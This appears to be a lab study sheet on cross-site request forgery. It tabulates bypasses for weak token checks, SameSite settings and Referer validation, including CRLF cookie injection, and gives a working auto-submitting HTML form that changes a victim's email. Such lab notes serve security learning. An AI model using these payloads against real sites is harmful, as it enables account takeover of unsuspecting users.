# CSRF

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| No defenses | `POST /my-account/change-email` | Auto-submitting form (hidden `email` + `document.forms[0].submit()`) | No token at all; cookie rides cross-site |
| Token validation depends on request method | change-email | Switch `POST`→`GET`, drop the `csrf` param | GET path isn't token-checked |
| Token validation depends on token being present | change-email | Omit the `csrf` parameter entirely | Server only validates the token when it's sent |
| Token not tied to user session | change-email | Use a valid token harvested from your own session | Server accepts any valid token, not just the victim's |
| Token tied to non-session cookie | change-email + search sink | Inject `csrf` cookie via `?search=...%0d%0aSet-Cookie:...`, then submit matching token | Token is only checked against a cookie you can set |
| Token duplicated in cookie | change-email | Set `csrf` cookie via injection = token in body (`fake`/`fake`) | "Double submit" compares body to cookie, both attacker-set |
| SameSite Lax bypass via method override | change-email | GET with `_method=POST` (top-level nav) | Lax allows top-level GET; override turns it into the POST |
| SameSite Strict bypass via client-side redirect | change-email via on-site redirect | Send victim to an on-site client-side redirect (`...?postId=...` that does `location=`) landing on the action | Request originates same-site, so Strict is satisfied |
| Referer validation depends on header being present | change-email | Add `<meta name="referrer" content="no-referrer">` to the PoC so no Referer is sent | Server only checks Referer when present; suppress it and the check is skipped |

## Notes

- Base PoC = auto-submit form or `<img>` GET; adapt action URL and fields.
- When a token is checked only against a cookie, set the cookie yourself (CRLF/search injection, sibling domain) then send a matching token.
- SameSite: Lax still allows top-level GET navigations; Strict falls to an on-site redirect/gadget.

## Exploit scripts (verbatim)

### Referer validation depends on header being present
`<meta name="referrer" content="no-referrer">` strips the Referer so the server skips validation.
```html
<!DOCTYPE html>
<html>
<meta name="referrer" content="no-referrer">
<body>
  <form method="POST" action="https://TARGET/my-account/change-email">
    <input type="hidden" name="email" value="f@g.com">
  </form>
  <script>document.forms[0].submit();</script>
</body>
</html>
```
